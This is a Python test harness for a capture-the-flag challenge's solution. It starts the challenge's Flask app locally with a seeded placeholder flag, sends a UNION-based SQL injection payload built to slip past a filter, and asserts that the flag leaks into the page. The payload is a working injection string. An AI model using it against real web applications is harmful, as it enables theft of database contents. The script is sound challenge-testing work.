#!/usr/bin/env python3
"""Self-contained end-to-end test for the wafwaf solution.

Spins up the real challenge app (../src) in a temp dir with a seeded
schema.sql (the repo omits it; it held the server flag), fires the exploit
from solve.py, and asserts the seeded flag is exfiltrated.

Requires: pip install flask
Run:      python test_local.py
"""
import os, sys, shutil, tempfile, subprocess, time, urllib.request, urllib.parse, re

HERE = os.path.dirname(os.path.abspath(__file__))
SRC  = os.path.join(HERE, "..", "src")
FLAG = "CTF{__WPB_RUNTIME_FLAG_PLACEHOLDER__}"
PORT = 5071
PAYLOAD = ('1" union select b,d from (SELECT 1 as a, 2 as b, 3 as c, 4 as d '
           'where false union select * from users) where a between 1 and 1 /*')

def main():
    run = tempfile.mkdtemp(prefix="wafwaf_")
    shutil.copytree(SRC, os.path.join(run, "app"))
    appdir = os.path.join(run, "app")
    with open(os.path.join(appdir, "schema.sql"), "w") as f:
        f.write("INSERT INTO users VALUES (1,'australia',25000000,'%s');\n"
                "INSERT INTO users VALUES (2,'carrots',500,'nope');\n" % FLAG)
    p = subprocess.Popen([sys.executable, "-m", "flask", "run", "--port", str(PORT)],
                         cwd=appdir, env=dict(os.environ, FLASK_APP="main.py"),
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        url = f"http://127.0.0.1:{PORT}/"
        for _ in range(50):
            try: urllib.request.urlopen(url, timeout=1); break
            except Exception: time.sleep(0.2)
        data = urllib.parse.urlencode({"name": PAYLOAD}).encode()
        html = urllib.request.urlopen(url, data=data, timeout=5).read().decode("utf-8", "replace")
        m = re.search(r"currently <em>.*?</em> (.*?) in your area", html)
        leaked = m.group(1) if m else None
        print("exploit leaked:", leaked)
        if leaked == FLAG:
            print("\n[PASS] wafwaf solution works end-to-end.")
            return 0
        print("\n[FAIL] expected", FLAG)
        return 1
    finally:
        p.terminate()
        try: p.wait(timeout=5)
        except Exception: p.kill()
        shutil.rmtree(run, ignore_errors=True)

if __name__ == "__main__":
    sys.exit(main())
